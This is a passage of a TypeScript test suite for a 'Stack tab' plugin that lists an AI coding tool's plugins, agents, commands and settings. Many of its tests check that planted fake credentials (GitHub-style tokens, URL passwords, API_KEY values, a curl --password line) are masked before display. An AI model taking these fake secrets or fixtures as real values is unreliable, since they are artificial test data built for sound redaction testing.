  on('classic.ConfigChange', () => ({}) as never)
  on('classic.InstructionsLoaded', () => ({}) as never)
  on('turn.complete', ($, e) => ({ text: e.answer }) as never)
  on('state.get', ($, e, next) => {
    const ref = e as { plugin: string; key: string }
    if (ref.plugin === 'engine' && ref.key === 'plugins') return { value: { value: s.plugins ?? [{ name: 'cockpit', scope: 'session', state: 'enabled' }, { name: 'broken', scope: 'user', state: 'failed' }], version: 1 } } as never
    if (ref.plugin === 'engine' && ref.key === 'servers') return { value: { value: [{ name: 'linear', scope: 'user', state: 'needs-auth' }, { name: 'db', scope: 'project', state: 'connected' }], version: 1 } } as never
    return next(e)
  })
  on('session.usage', () => (s.isUsageBroken?.() ? ({ value: { startedAt: 0, rateLimits: [] } } as never) : {
    value: {
      startedAt: 0,
      context: {
        window: 200_000,
        breakdown: {
          skills: { totalSkills: 1, includedSkills: 1, tokens: 400, skillFrontmatter: [{ name: 'deploy-check', source: 'projectSettings', tokens: 400 }] },
          agents: [{ agentType: 'code-reviewer', source: 'projectSettings', tokens: 210 }],
          memoryFiles: [{ path: `${ROOT}/CLAUDE.md`, type: 'Project', tokens: 2100 }],
          mcpTools: [{ name: 'mcp__db__q', serverName: 'db', tokens: 400, isLoaded: true }],
          isAutoCompactEnabled: true,
        },
      },
      rateLimits: [],
    },
  }) as never)
  on('command.list', async () => {
    reads.n += 1
    if (s.commandDelay) await clock.sleep(s.commandDelay)
    const list = s.commands?.() ?? [
      { name: 'ship-it', description: 'Push and open a PR', source: 'user' },
      { name: 'stack', description: 'Show or hide the Stack tab', source: 'plugin', plugin: 'cockpit' },
      ...Array.from({ length: s.manyCommands ?? 1 }, (_, i) => ({ name: `built-${String(i).padStart(2, '0')}`, description: 'A built-in', source: 'builtin' })),
    ]
    return list === 'fail' ? ({ deny: s.commandsWhy ?? 'command list unavailable' } as never) : ({ value: list } as never)
  })
  on('settings.read', ($, e) => {
    if (e.source === 'user') return { value: { model: 'opus', env: { GITHUB_TOKEN: TOKEN }, hooks: { Stop: [{ hooks: [{ type: 'command', command: `say ${TOKEN}` }] }] } } } as never
    if (e.source === 'project') return { value: { model: 'sonnet' } } as never
    if (e.source) return { value: {} } as never
    return { value: { model: 'sonnet', env: { GITHUB_TOKEN: TOKEN }, hooks: {} } } as never
  })
  on('config.list', () => ({ value: [] }) as never)
  return { clock, reads }
}

const start = async ($: Engine, clock: ReturnType<typeof mock.clock>) => {
  await $.session.start({ surface: 'terminal', isInteractive: true, cwd: ROOT })
  await clock.settle()
}

const keys = async (ui: { findAll: (q: { type: string }) => Promise<{ key: string | undefined }[]> }) => (await ui.findAll({ type: 'Button' })).map(b => b.key ?? '')

test('each row says whether it comes from this repo or is global, and a title counts those of this repo', async ($, on) => {
  const e = engine(on)
  await start($, e.clock)
  const ui = await $.ui.mount({ ...tab('cockpit-stack', { columns: 60 }), surface: 'terminal' })
  const row = async (key: string) => (await ui.find({ type: 'Button', key }))?.text
  expect(await row('row-agents:project:code-reviewer')).toMatch(/ this repo 210$/)
  expect(await row('row-agents:user:code-reviewer')).toMatch(/ global$/)
  expect(await row('row-plugins:user:broken')).toMatch(/ global$/)
  expect(await row('row-commands:built in:/built-00')).toMatch(/ built in$/)
  expect(await row('fold-agents')).toMatch(/^▾ Agents 2 · 1 from this repo/)
  expect(await row('fold-plugins')).not.toContain('from this repo')
  await ui.unmount()
})

for (const [scope, said] of [['project', 'repo plugin'], ['user', 'global plugin'], ['session', 'plugin']] as const) {
  test(`what a plugin brings is told apart by where the plugin is set on: ${scope}`, async ($, on) => {
    const e = engine(on, { plugins: [{ name: 'cockpit', scope, state: 'enabled' }] })
    await start($, e.clock)
    const ui = await $.ui.mount({ ...tab('cockpit-stack', { columns: 60 }), surface: 'terminal' })
    expect((await ui.find({ type: 'Button', key: 'row-commands:plugin:/stack' }))?.text).toMatch(new RegExp(`/stack +${said}$`))
    await ui.unmount()
  })
}

for (const surface of SURFACES) {
  test(`the tab lists each kind with counts, problems first, each row with its state and scope (${surface})`, async ($, on) => {
    const e = engine(on)
    await start($, e.clock)
    const ui = await $.ui.mount({ ...tab('cockpit-stack', { columns: 60 }), surface })
    expect(await ui.find({ type: 'Text', text: /^◆ \d+ things need a look$/ })).toBeDefined()
    expect(await ui.find({ type: 'Text', text: /^▾ Plugins $/ })).toBeDefined()
    const rows = (await keys(ui)).filter(k => k.startsWith('row-plugins'))
    expect(rows).toEqual(['row-plugins:user:broken', 'row-plugins:session:cockpit'])
    expect(await ui.find({ type: 'Text', text: /^failed to load$/ })).toMatchObject({ props: { color: 'error' } })
    expect(await ui.find({ type: 'Text', text: /^needs sign-in$/ })).toMatchObject({ props: { color: 'warning' } })
    expect(await ui.find({ type: 'Text', text: /^shadowed by project$/ })).toMatchObject({ props: { color: 'warning' } })
    // Rows line up in spaces: on the monospaced cell.
    expect(JSON.stringify(await ui.drawn())).toContain('"mono":true')
    await ui.unmount()
  })

  test(`a press opens a row: where it's defined and what it shadows; a second press closes it (${surface})`, async ($, on) => {
    const e = engine(on)
    await start($, e.clock)
    const ui = await $.ui.mount({ ...tab('cockpit-stack', { columns: 60 }), surface })
    await ui.press({ key: 'row-agents:project:code-reviewer' })
    expect(await ui.find({ type: 'Text', text: 'Defined in: .claude/agents/code-reviewer.md' })).toBeDefined()
    expect(await ui.find({ type: 'Text', text: 'Shadows: user (~/.claude/agents/code-reviewer.md)' })).toBeDefined()
    expect(await ui.find({ type: 'Text', text: 'Description: Reviews diffs for this repo' })).toBeDefined()
    await ui.press({ key: 'row-agents:project:code-reviewer' })
    expect(await ui.find({ type: 'Text', text: 'Defined in: .claude/agents/code-reviewer.md' })).toBeUndefined()
    await ui.unmount()
  })

  test(`filters keep what's active, or what needs a look (${surface})`, async ($, on) => {
    const e = engine(on)
    await start($, e.clock)
    const ui = await $.ui.mount({ ...tab('cockpit-stack', { columns: 60 }), surface })
    await ui.press({ key: 'filter-problems' })
    let rows = (await keys(ui)).filter(k => k.startsWith('row-'))
    expect(rows).toContain('row-plugins:user:broken')
    expect(rows).not.toContain('row-plugins:session:cockpit')
    expect(rows.some(k => k.startsWith('row-settings'))).toBe(false)
    await ui.press({ key: 'filter-active' })
    rows = (await keys(ui)).filter(k => k.startsWith('row-'))
    expect(rows).toContain('row-plugins:session:cockpit')
    expect(rows).not.toContain('row-plugins:user:broken')
    await ui.press({ key: 'filter-all' })
    rows = (await keys(ui)).filter(k => k.startsWith('row-'))
    expect(rows).toContain('row-plugins:user:broken')
    await ui.unmount()
  })

  test(`a title folds its section (${surface})`, async ($, on) => {
    const e = engine(on)
    await start($, e.clock)
    const ui = await $.ui.mount({ ...tab('cockpit-stack', { columns: 60 }), surface })
    await ui.press({ key: 'fold-settings' })
    expect((await keys(ui)).some(k => k.startsWith('row-settings'))).toBe(false)
    expect(await ui.find({ type: 'Text', text: /^▸ Settings $/ })).toBeDefined()
    await ui.press({ key: 'fold-settings' })
    expect((await keys(ui)).some(k => k.startsWith('row-settings'))).toBe(true)
    await ui.unmount()
  })

  test(`credentials never reach the tab: env by name, commands masked (${surface})`, async ($, on) => {
    const e = engine(on)
    await start($, e.clock)
    const ui = await $.ui.mount({ ...tab('cockpit-stack', { columns: 100 }), surface })
    await ui.press({ key: 'row-servers:project:db' })
    const drawn = JSON.stringify(await ui.drawn())
    expect(drawn).not.toContain(TOKEN)
    expect(drawn).toContain('1 variable: GITHUB_TOKEN')
    expect(drawn).toContain('Runs: npx db-mcp --… …')
    expect(drawn).toContain('Environment: DB_TOKEN (values hidden)')
    await ui.unmount()
  })
}

test('definitions linked in (a dotfiles repo) are read through the link: a shadowed copy stays, a command keeps its scope', async ($, on) => {
  const e = engine(on, { links: [`${HOME}/.claude/agents/code-reviewer.md`, `${ROOT}/.claude/commands/ship-it.md`, `${ROOT}/.claude/skills/deploy-check`] })
  await start($, e.clock)
  const ui = await $.ui.mount({ ...tab('cockpit-stack', { columns: 80 }), surface: 'terminal' })
  const rows = await keys(ui)
  expect(rows).toContain('row-agents:user:code-reviewer')
  expect(rows).toContain('row-commands:project:/ship-it')
  expect(rows).toContain('row-skills:project:deploy-check')
  await ui.press({ key: 'row-commands:project:/ship-it' })
  expect(await ui.find({ type: 'Text', text: 'Defined in: .claude/commands/ship-it.md' })).toBeDefined()
  await ui.unmount()
})

test('CLAUDE_CONFIG_DIR stands in for ~/.claude', async ($, on) => {
  const e = engine(on, { home: '/elsewhere', configDir: `${HOME}/.claude` })
  await start($, e.clock)
  const ui = await $.ui.mount({ ...tab('cockpit-stack', { columns: 80 }), surface: 'terminal' })
  expect(await keys(ui)).toContain('row-agents:user:code-reviewer')
  await ui.unmount()
})

test("a folder holding more than is read says how many it left; a frontmatter past the head shows no piece of a line", async ($, on) => {
  const long = `---\nname: wordy\ndescription: ${'a long description '.repeat(300)}END\n---\n`
  const files = {
    ...Object.fromEntries(Array.from({ length: 130 }, (_, i) => [`${HOME}/.claude/commands/c${String(i).padStart(3, '0')}.md`, '---\ndescription: one\n---\n'])),
    [`${ROOT}/.claude/agents/wordy.md`]: long,
  }
  const e = engine(on, { files })
  await start($, e.clock)
  const ui = await $.ui.mount({ ...tab('cockpit-stack', { columns: 80 }), surface: 'terminal' })
  const all = (await ui.findAll({ type: 'Text' })).map(t => t.text)
  expect(all.some(t => t.includes('10 more entries of the commands folders not read: the tab reads the first 120 of a folder.'))).toBe(true)
  await ui.press({ key: 'row-agents:project:wordy' })
  const shown = (await ui.findAll({ type: 'Text' })).map(t => t.text).join('\n')
  expect(shown).toContain('wordy')
  expect(shown).not.toContain('a long description')
  await ui.unmount()
})

test('a long section shows its first rows and says how many more; a press shows them all', async ($, on) => {
  const e = engine(on, { manyCommands: 20 })
  await start($, e.clock)
  const ui = await $.ui.mount({ ...tab('cockpit-stack', { columns: 60 }), surface: 'terminal' })
  expect((await keys(ui)).filter(k => k.startsWith('row-commands'))).toHaveLength(8)
  expect(await ui.find({ type: 'Button', key: 'expand-commands' })).toMatchObject({ props: { label: '… 14 more' } })
  await ui.press({ key: 'expand-commands' })
  expect((await keys(ui)).filter(k => k.startsWith('row-commands'))).toHaveLength(22)
  expect(await ui.find({ type: 'Button', key: 'expand-commands' })).toMatchObject({ props: { label: 'show fewer' } })
  await ui.unmount()
})

test('while it reads, it says so; a list that fails says why', async ($, on) => {
  const e = engine(on, { commandDelay: 5_000, commands: () => 'fail' })
  await $.session.start({ surface: 'terminal', isInteractive: true, cwd: ROOT })
  const ui = await $.ui.mount({ ...tab('cockpit-stack', { columns: 60 }), surface: 'terminal' })
  expect(await ui.find({ type: 'Text', text: /^◐ reading what's live…$/ })).toBeDefined()
  await e.clock.advance(5_000)
  expect(await ui.find({ type: 'Text', text: "The commands couldn't be listed: command list unavailable" })).toBeDefined()
  await ui.unmount()
})

// The credential stands across the 160th character of the reason, where it was once cut before being covered.
for (const [lead, tail] of [
  [145, 'ghp' + '_' + 'a1B2c3D4e5F6'.repeat(3)],
  [135, 'https://bob:' + 'hunter' + '2secretvalue' + '@host.example/x'],
] as const) {
  test(`why a list failed is covered before it is cut, so no piece of a credential near the cut shows (${tail.slice(0, 5)})`, async ($, on) => {
    const e = engine(on, { commands: () => 'fail', commandsWhy: `${'word '.repeat(lead / 5)}${tail}` })
    await start($, e.clock)
    const ui = await $.ui.mount({ ...tab('cockpit-stack', { columns: 120 }), surface: 'terminal' })
    await e.clock.settle()
    const note = (await ui.findAll({ type: 'Text' })).map(t => t.text).find(t => t.startsWith("The commands couldn't be listed: word"))
    expect(note).toBeDefined()
    expect([note?.includes('a1B2c3'), note?.includes('hunter')]).toEqual([false, false])
    await ui.unmount()
  })
}

test("it reads again when settings or instructions change while it's shown, and only once drawn when hidden", async ($, on) => {
  let isShown = true
  const e = engine(on, { isShown: () => isShown })
  await start($, e.clock)
  const first = e.reads.n
  await $.classic.ConfigChange({ source: 'user_settings' })
  await e.clock.settle()
  expect(e.reads.n).toBe(first + 1)
  await $.classic.InstructionsLoaded({ file_path: `${ROOT}/CLAUDE.md`, memory_type: 'Project', load_reason: 'nested_traversal' })
  await e.clock.settle()
  expect(e.reads.n).toBe(first + 2)
  isShown = false
  await $.classic.ConfigChange({ source: 'project_settings' })
  await $.classic.InstructionsLoaded({ file_path: `${ROOT}/CLAUDE.md`, memory_type: 'Project', load_reason: 'session_start' })
  await e.clock.settle()
  expect(e.reads.n).toBe(first + 2)
  // Drawn again, it reads what went stale meanwhile, once.
  isShown = true
  const ui = await $.ui.mount({ ...tab('cockpit-stack'), surface: 'terminal' })
  await e.clock.settle()
  expect(e.reads.n).toBe(first + 3)
  await ui.unmount()
})

test('a change heard while a read is under way is read once more after it', async ($, on) => {
  let isShown = true
  let commands = [{ name: 'old', description: '', source: 'builtin' }]
  const e = engine(on, { isShown: () => isShown, commandDelay: 2_000, commands: () => commands })
  await start($, e.clock)
  await e.clock.advance(2_000)
  const first = e.reads.n
  await $.classic.ConfigChange({ source: 'user_settings' })
  await e.clock.advance(500)
  commands = [{ name: 'new', description: '', source: 'builtin' }]
  await $.classic.ConfigChange({ source: 'user_settings' })
  await e.clock.advance(5_000)
  expect(e.reads.n).toBe(first + 2)
  const ui = await $.ui.mount({ ...tab('cockpit-stack'), surface: 'terminal' })
  expect(await keys(ui)).toContain('row-commands:built in:/new')
  await ui.unmount()
  void isShown
})

test('shown again after a turn passed while it was hidden, it reads what the engine gained', async ($, on) => {
  let isShown = true
  const commands = [{ name: 'ship-it', description: 'Push and open a PR', source: 'user' }]
  const e = engine(on, { isShown: () => isShown, commands: () => commands })
  await start($, e.clock)
  let ui = await $.ui.mount({ ...tab('cockpit-stack'), surface: 'terminal' })
  await e.clock.settle()
  await ui.unmount()
  isShown = false
  commands.push({ name: 'brand-new', description: '', source: 'user' })
  await $.turn.complete({ turnId: 't1', reason: 'answer', answer: 'ok' } as never)
  await e.clock.advance(5 * 60_000)
  isShown = true
  ui = await $.ui.mount({ ...tab('cockpit-stack'), surface: 'terminal' })
  await e.clock.settle()
  expect(await keys(ui)).toContain('row-commands:user or project:/brand-new')
  await ui.unmount()
})

test('the home page has what is live read once, and again when it changes while the page shows', async ($, on) => {
  const pane = { isShown: true }
  const e = engine(on, { at: 'home', isShown: () => pane.isShown })
  await start($, e.clock)
  const line = async (ui: Awaited<ReturnType<typeof mountHome>>) => (await ui.findAll({ type: 'Text' })).map(t => t.text).find(t => /need(s)? a look$|nothing wrong$/.test(t))
  const mountHome = () => $.ui.mount({ ...tab('cockpit-home', { columns: 72, rows: 40 }), surface: 'terminal' })
  const ui = await mountHome()
  await e.clock.settle()
  const first = e.reads.n
  expect(first).toBeGreaterThan(0)
  expect(await line(ui)).toBeDefined()
  await ui.redraw()
  await e.clock.settle()
  expect(e.reads.n).toBe(first)
  await $.classic.ConfigChange({ source: 'user_settings' })
  await e.clock.advance(5_000)
  expect(e.reads.n).toBe(first + 1)
  // Hidden, it is read by nobody.
  pane.isShown = false
  await $.classic.ConfigChange({ source: 'user_settings' })
  await e.clock.advance(5_000)
  expect(e.reads.n).toBe(first + 1)
  await ui.unmount()
})

// The command reads nothing itself: the drawing does, once the tab is in view.
for (const how of ['opened before it is placed', 'closed and opened again'] as const) {
  test(`${how}, with no turn between, its next drawing reads what the engine gained`, async ($, on) => {
    const pane = { isShown: true }
    const commands = [{ name: 'ship-it', description: 'Push and open a PR', source: 'user' }]
    // Closing it hides it, as a real pane does; opening it before it is placed shows nothing yet.
    const e = engine(on, { isShown: () => pane.isShown, commands: () => commands, ...(how === 'closed and opened again' ? { pane } : {}) })
    await start($, e.clock)
    let ui = await $.ui.mount({ ...tab('cockpit-stack'), surface: 'terminal' })
    await e.clock.settle()
    await ui.unmount()
    commands.push({ name: 'brand-new', description: '', source: 'user' })
    const before = e.reads.n
    const run = () => $.command.run({ command: 'cockpit-stack', args: '', origin: { kind: 'composer' }, presentation: { isFullscreen: false, columns: 120 } })
    if (how === 'closed and opened again') await run()
    pane.isShown = false
    await run()
    await e.clock.settle()
    expect(e.reads.n).toBe(before)
    pane.isShown = true
    ui = await $.ui.mount({ ...tab('cockpit-stack'), surface: 'terminal' })
    await e.clock.settle()
    expect(await keys(ui)).toContain('row-commands:user or project:/brand-new')
    await ui.unmount()
  })
}

test('the head says when it was read, as a time that stays true; past ten minutes a drawing reads again', async ($, on) => {
  const e = engine(on)
  await start($, e.clock)
  const ui = await $.ui.mount({ ...tab('cockpit-stack', { columns: 60 }), surface: 'terminal' })
  await e.clock.settle()
  expect(await ui.find({ type: 'Text', text: ` · read at ${hm(1_000_000)}` })).toBeDefined()
  await ui.unmount()
  const before = e.reads.n
  await e.clock.advance(11 * 60_000)
  const again = await $.ui.mount({ ...tab('cockpit-stack', { columns: 60 }), surface: 'terminal' })
  await e.clock.settle()
  expect(e.reads.n).toBe(before + 1)
  await again.unmount()
})

test('a read that fails says so above what was read before, until one works', async ($, on) => {
  let isBroken = false
  const e = engine(on, { isUsageBroken: () => isBroken })
  await start($, e.clock)
  const ui = await $.ui.mount({ ...tab('cockpit-stack', { columns: 80 }), surface: 'terminal' })
  await e.clock.settle()
  const said = async () => (await ui.findAll({ type: 'Text' })).map(t => t.text).filter(t => t.startsWith('✕ couldn'))
  expect(await said()).toEqual([])
  isBroken = true
  await e.clock.advance(60_000)
  await ui.press({ key: 'refresh' })
  await e.clock.settle()
  const [line] = await said()
  expect(line).toBe(`✕ couldn't read at ${hm(1_060_000)}: an answer came in a shape the tab can't read. What was read before is below.`)
  expect(await keys(ui)).toContain('row-agents:project:code-reviewer')
  isBroken = false
  await ui.press({ key: 'refresh' })
  await e.clock.settle()
  expect(await said()).toEqual([])
  await ui.unmount()
})

test('a first read that fails is not started again by the drawing of its failure', async ($, on) => {
  let isBroken = true
  const e = engine(on, { isUsageBroken: () => isBroken })
  await start($, e.clock)
  const ui = await $.ui.mount({ ...tab('cockpit-stack', { columns: 80 }), surface: 'terminal' })
  await e.clock.settle()
  const tried = e.reads.n
  expect((await ui.findAll({ type: 'Text' })).some(t => t.text.startsWith("✕ couldn't read at"))).toBe(true)
  await e.clock.advance(5_000)
  await e.clock.advance(60_000)
  expect(e.reads.n).toBe(tried)
  // Refresh still reads, and so does a drawing once ten minutes have passed since the try.
  await ui.press({ key: 'refresh' })
  await e.clock.settle()
  expect(e.reads.n).toBe(tried + 1)
  await e.clock.advance(11 * 60_000)
  await ui.press({ key: 'filter-active' })
  await e.clock.settle()
  expect(e.reads.n).toBe(tried + 2)
  await e.clock.advance(5_000)
  expect(e.reads.n).toBe(tried + 2)
  isBroken = false
  await ui.press({ key: 'refresh' })
  await e.clock.settle()
  expect((await ui.findAll({ type: 'Text' })).some(t => t.text.startsWith('✕ couldn'))).toBe(false)
  await ui.unmount()
})

test('refresh reads again; it never polls', async ($, on) => {
  const e = engine(on)
  await start($, e.clock)
  const ui = await $.ui.mount({ ...tab('cockpit-stack'), surface: 'desktop' })
  await e.clock.settle()
  const before = e.reads.n
  await e.clock.advance(5 * 60_000)
  expect(e.reads.n).toBe(before)
  await ui.press({ key: 'refresh' })
  await e.clock.settle()
  expect(e.reads.n).toBe(before + 1)
  await ui.unmount()
})

test('the command opens the sidebar at the tab, which reads once drawn, and hides it again', async ($, on) => {
  const pane = { isShown: false }
  const e = engine(on, { isShown: () => pane.isShown, pane })
  await start($, e.clock)
  const run = () => $.command.run({ command: 'cockpit-stack', args: '', origin: { kind: 'composer' }, presentation: { isFullscreen: false, columns: 120 } })
  const before = e.reads.n
  expect((await run()).text).toBe('Stack tab open')
  const ui = await $.ui.mount({ ...tab('cockpit-stack'), surface: 'terminal' })
  await e.clock.settle()
  expect(e.reads.n).toBe(before + 1)
  await ui.unmount()
  expect((await run()).text).toBe('sidebar hidden; /cockpit shows it again')
})

test('with the tab turned off, nothing of the stack registers', { options: { stackTab: false } }, async ($, on) => {
  const e = engine(on)
  on('ui.render', () => ({ type: 'Text', props: {}, children: ['engine'] }))
  await start($, e.clock)
  expect(e.reads.n).toBe(0)
  const ui = await $.ui.mount({ ...tab('cockpit-stack'), surface: 'terminal' })
  expect(await ui.find({ type: 'Text', text: 'engine' })).toBeDefined()
  await ui.unmount()
})

test('as a widget, the tab is a glance: how many things need a look', async ($, on) => {
  const e = engine(on)
  await start($, e.clock)
  const seat = tab('cockpit-stack', { columns: 30 })
  const ui = await $.ui.mount({ ...seat, props: { ...seat.props, placement: 'widget' }, surface: 'desktop' })
  expect(await ui.find({ type: 'Text', text: /^◆ \d+ need a look$/ })).toBeDefined()
  expect(await ui.findAll({ type: 'Button' })).toHaveLength(0)
  await ui.unmount()
})

test('as a widget, one thing needs a look', () => {
  const snapshot: StackSnapshot = { at: 1, notes: [{ kind: 'skills', text: 'x', isProblem: true }], items: [] }
  const tree = JSON.stringify(drawStack(UI, { now: 1, columns: 30, isWidget: true, snapshot, isReading: false, view: { filter: 'all', open: null, folded: [], expanded: [] }, spinner: '◐' }, NONE))
  expect(tree).toContain('◆ 1 needs a look')
})

// ── learned in the second round, and a drawing that fails ──

// Few fillers and few rounds: beside the shared search each reading of 4 MB takes a fifth of a second, and a busy Mac more.
test('a secret at the very end of 1 MB and of 4 MB is still hidden, and in even time', { timeoutMs: 300_000 }, () => {
  const key = 'ghp' + '_' + 'a1B2c3D4e5F6'.repeat(3)
  const pw = 'hunter' + '2word9'
  const tails = [` ${key}`, ` --password=${pw}`, ` -p${pw}`, ` TOKEN=${pw} node x.js`, ` https://user:${pw}@example.com/x`, ` ${pw}`]
  const fills = ['npm run build ', `x"y `, '<<EOF\nx\nEOF\n']
  const page = (fill: string, size: number, tail: string) => fill.repeat(Math.ceil(size / fill.length)).slice(0, size) + tail
  // Each reader of text from outside. A program and its script stand first, so the secret is never the one word a command shows.
  const readers: ((text: string) => string)[] = [
    text => commandText(`node x.js ${text}`, [], 1_000_000),
    text => commandText('node', ['x.js', text], 1_000_000),
    text => ruleText(`Bash(node x.js ${text})`, 1_000_000),
    text => ruleText(`Read(${text})`, 1_000_000),
    text => valueText('awsAuthRefresh', `node x.js ${text}`),
    text => valueText('statusLine', { command: `node x.js ${text}` }),
    text => valueText('anythingElse', text),
    text => hostOf(text),
  ]
  for (const fill of fills) {
    for (const size of [1_000_000, 4_000_000]) {
      // Every tail at 1 MB; at 4 MB the bare word, which no shape gives away.
      for (const tail of size === 1_000_000 ? tails : [tails[5] as string]) {
        const text = page(fill, size, tail)
        for (const [i, read] of readers.entries()) {
          const said = read(text)
          expect([fill, size, i, said.includes(pw), said.includes('a1B2c3D4e5F6')]).toEqual([fill, size, i, false, false])
        }
      }
      // By shape alone: a key, and a URL's password.
      for (const tail of [tails[0] as string, tails[4] as string]) {
        const text = page(fill, size, tail)
        for (const said of [safe(text, 5_000_000), plainWords(text, 1_000_000), valueText('model', text), drawFailure(new Error(text))]) expect([fill, size, said.includes(pw), said.includes('a1B2c3D4e5F6')]).toEqual([fill, size, false, false])
      }
    }
  }
  const best = (size: number) => {
    let ms = 0
    for (const fill of fills.slice(0, 2)) {
      const text = page(fill, size, tails[0] as string)
      const from = performance.now()
      safe(text, 5_000_000)
      drawFailure(new Error(text))
      commandText(`node x.js ${text}`)
      plainWords(text)
      ms += performance.now() - from
    }
    return ms
  }
  let least = Infinity
  let most = Infinity
  let isEven = false
  for (let round = 0; round < 10 && !isEven; round++) {
    least = Math.min(least, best(1_000_000))
    most = Math.min(most, best(4_000_000))
    isEven = most < Math.max(5, least * 10)
  }
  expect(isEven).toBe(true)
})

test('text with color codes or unseen characters is covered as read with them as gaps and with them gone; a URL keeps no password', () => {
  const key = 'ghp' + '_' + 'a1B2c3D4e5F6'.repeat(3)
  const pw = 'hunter' + '2word9'
  const E = '\u001b'
  for (const text of [
    `uses ${key.slice(0, 20)}\u200b${key.slice(20)}`,
    `uses ${key.slice(0, 20)}${E}[0m${key.slice(20)}`,
    `uses ${key.slice(0, 20)}\ufeff${key.slice(20)}`,
    `uses ${E}[1m${key}${E}[0m`,
    `see https://user:${pw}@example.com/x`,
    `see https://user:${E}[1m${pw}${E}[0m@example.com`,
    `see postgres://api:${pw}@db.internal:5432/app`,
  ]) {
    const said = safe(text, 240)
    for (const part of [pw, key.slice(0, 20), key.slice(20)]) expect([text, said.includes(part)]).toEqual([text, false])
    expect([text, /[\u001b\u200b\ufeff\u2029]/.test(said)]).toEqual([text, false])
  }
  expect(safe(`see https://user:${pw}@example.com/x`, 240)).toBe('see https://user:…@example.com/x')
  // What holds no secret reads as it would without them.
  expect(safe(`${E}[31mReviews${E}[0m diffs for this repo`)).toBe('Reviews diffs for this repo')
  expect(safe('Reviews diffs at 10:30 for a@b.example')).toBe('Reviews diffs at 10:30 for a@b.example')
  // Free text shows an address by its host alone: a login made of plain words is a password all the same.
  expect(plainWords(`opus https://user:${pw}@example.com/x`)).toBe('opus example.com')
  expect(plainWords('opus https://user:sesame@example.com/x')).toBe('opus example.com')
  expect(plainWords('opus user:sesame@example.com')).toBe('opus …')
  expect(plainWords('opus https://docs.example.com/a/b')).toBe('opus docs.example.com')
  expect(plainWords('opus me@example.com')).toBe('opus me@example.com')
  expect(valueText('model', `https://user:${pw}@example.com`)).toBe('example.com')
})

test('why a drawing failed is said in one line of 160 at most, with a credential covered and an escape sequence gone', () => {
  const key = 'ghp' + '_' + 'x'.repeat(36)
  const said = drawFailure(new Error(`the clock is \u001b[31mgone\u001b[0m\n token ${key} ${'and on '.repeat(60)}`))
  expect(said.startsWith('The Stack tab could not draw: the clock is')).toBe(true)
  expect(said).not.toContain('x'.repeat(8))
  expect(said).not.toContain('\u001b')
  expect(said).not.toContain('\n')
  expect(said.length <= 160).toBe(true)
  expect(drawFailure(new Error(''))).toBe('The Stack tab could not draw: no reason given')
})

// The engine's stand-in with a clock that can be refused: an event takes one hook, so this wraps the mock's.
function refusable(on: On, refusal: { why: string }): On {
  const raw = on as unknown as (...all: unknown[]) => unknown
  return ((event: string, ...rest: unknown[]) => {
    if (event !== 'clock.now') return raw(event, ...rest)
    const answer = rest[rest.length - 1] as (...all: unknown[]) => unknown
    return raw('clock.now', (...all: unknown[]) => (refusal.why ? { deny: refusal.why } : answer(...all)))
  }) as unknown as On
}

for (const surface of SURFACES) {
  test(`a drawing that fails says so in the pane, the reason covered and on one line; a press that fails rejects nothing (${surface})`, async ($, on) => {
    const refusal = { why: '' }
    let isWriteDown = false
    on('state.set', { plugin: 'cockpit' }, (($: unknown, e: unknown, next: (e: unknown) => unknown) => (isWriteDown ? { deny: 'disk full' } : next(e))) as never)
    const e = engine(refusable(on, refusal))
    await start($, e.clock)
    const ui = await $.ui.mount({ ...tab('cockpit-stack', { columns: 60 }), surface })
    expect(await ui.find({ type: 'Text', text: /could not draw/ })).toBeUndefined()
    // Presses whose writes are refused: nothing rejects into the engine.
    isWriteDown = true
    await ui.press({ key: 'filter-problems' })
    await ui.press({ key: 'fold-plugins' })
    await ui.press({ key: 'row-plugins:user:broken' })
    await ui.press({ key: 'refresh' })
    await e.clock.settle()
    await ui.unmount()
    const key = 'ghp' + '_' + 'x'.repeat(36)
    refusal.why = `the clock is \u001b[31mgone\u001b[0m\n token ${key} ${'and on '.repeat(60)}`
    const failed = await $.ui.mount({ ...tab('cockpit-stack', { columns: 60 }), surface })
    const lines = await failed.findAll({ type: 'Text' })
    expect(lines).toHaveLength(1)
    expect(lines[0]!.props.color).toBe('error')
    const said = lines[0]!.text
    expect(said.startsWith('The Stack tab could not draw: ')).toBe(true)
    expect(said).toContain('the clock is')
    expect(said).not.toContain('x'.repeat(8))
    expect(said).not.toContain('\u001b')
    expect(said).not.toContain('\n')
    expect(said.length <= 160).toBe(true)
    await failed.unmount()
    // Once the clock answers again, so does the tab.
    refusal.why = ''
    isWriteDown = false
    const again = await $.ui.mount({ ...tab('cockpit-stack', { columns: 60 }), surface })
    await e.clock.settle()
    expect(await again.find({ type: 'Text', text: /could not draw/ })).toBeUndefined()
    await again.unmount()
  })
}

test('a URL\'s password that holds an @ is hidden to its last one, and a path that holds one is kept', () => {
  expect(safe('see https://bob:p@ssw0rdLong@host/x', 240)).toBe('see https://bob:…@host/x')
  expect(safe('see postgres://bob:aa11@bb22@cc33@db/x', 240)).toBe('see postgres://bob:…@db/x')
  expect(safe('see https://bob:qq77zz@reg.example/@scope/pkg', 240)).toBe('see https://bob:…@reg.example/@scope/pkg')
  expect(safe('see https://:qq77zz@reg.example/x', 240)).toBe('see https://:…@reg.example/x')
  expect(safe('see https://reg.example/@scope/pkg and mail a@b.example', 240)).toBe('see https://reg.example/@scope/pkg and mail a@b.example')
})

test('a secret that only its place gives away is covered in text from outside, and in why a drawing failed', () => {
  const value = 'hunter' + '2secretvalue'
  const E = '\u001b'
  for (const text of [`API_KEY=${value}`, `failed: API_KEY=${value} was refused`, `API_KEY=${E}[1m${value}${E}[0m`, `API_KEY=${value.slice(0, 6)}${E}[0m${value.slice(6)}`, `${E}[31mAPI_KEY${E}[0m=${value}`, `curl --password ${value} https://a.example`]) {
    for (const said of [safe(text, 240), drawFailure(new Error(text))]) {
      expect([text, said.includes(value), said.includes(value.slice(0, 6)), said.includes(value.slice(6))]).toEqual([text, false, false, false])
    }
  }
  // A description with no secret in it reads as it did.
  for (const text of ['Reviews diffs for this repo', 'Push and open a PR: runs the tests first', 'Use when a deploy needs a second look (staging only)']) expect(safe(text)).toBe(text)
})

test('a long text is read to a limit before it is covered, and a secret across that place shows no half of itself', { timeoutMs: 60_000 }, () => {
  const key = 'ghp' + '_' + 'a1B2c3D4e5F6'.repeat(3)
  const pw = 'hunter' + '2word9'
  for (const lead of [`note ${' '.repeat(7990)}`, 'e '.repeat(3990)]) {
    for (let shift = 0; shift <= 60; shift += 4) {
      for (const tail of [key, `API_KEY=${pw}`, `https://user:${pw}@example.com/x`]) {
